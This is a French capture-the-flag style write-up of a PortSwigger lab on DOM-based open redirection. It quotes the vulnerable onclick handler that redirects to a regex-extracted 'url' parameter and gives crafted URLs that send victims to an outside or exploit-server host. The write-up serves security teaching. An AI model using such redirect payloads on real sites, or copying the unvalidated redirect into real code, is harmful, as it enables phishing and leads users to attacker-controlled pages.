---
icon: code-branch
---

# Redirection ouverte basée sur le DOM

### DOM-based open redirection

{% embed url="https://portswigger.net/web-security/dom-based/open-redirection/lab-dom-open-redirection" %}

Ce laboratoire contient une vulnérabilité de redirection ouverte côté DOM. L'objectif est d'exploiter cette vulnérabilité pour rediriger la victime vers le serveur d'exploit.

**Fragment vulnérable (bouton « back to blog »)**\
Le code d'action associé au bouton dans la section commentaires est :

{% code overflow="wrap" %}
```javascript
onclick='returnUrl = /url=(https?:\/\/.+)/.exec(location); location.href = returnUrl ? returnUrl[1] : "/"'
```
{% endcode %}

<figure><img src="../../.gitbook/assets/{1424D7A8-D049-42F4-B8B1-47FA143FBA38}.png" alt=""><figcaption></figcaption></figure>

Ce script extrait un paramètre `url` depuis l'URL courante à l'aide d'une expression régulière et redirige vers sa valeur si elle existe ; sinon il renvoie à la racine (`/`).

**Principe d'exploitation**\
Il suffit d'ajouter `&url=<cible>` à l'URL du post. Lorsque l'utilisateur clique sur « back to blog », le script récupère ce paramètre et le navigateur est redirigé vers la cible fournie.

**Exemples d'URL**

{% code overflow="wrap" %}
```
https://0a9700fa04b783118073038f00bc00eb.web-security-academy.net/post?postId=1&url=https://jord4n.pro
```
{% endcode %}

* — après chargement, cliquer sur _back to blog_ redirige vers `https://jord4n.pro`.

<figure><img src="../../.gitbook/assets/{77876782-7E83-4C36-8766-5A11B5AC71AB}.png" alt=""><figcaption></figcaption></figure>

Pour le laboratoire (rediriger vers le serveur d'exploit) :

{% code overflow="wrap" %}
```
https://0a9700fa04b783118073038f00bc00eb.web-security-academy.net/post?postId=1&url=https://exploit-0abf00fb04aa83b480d502ca019900d1.exploit-server.net/
```
{% endcode %}
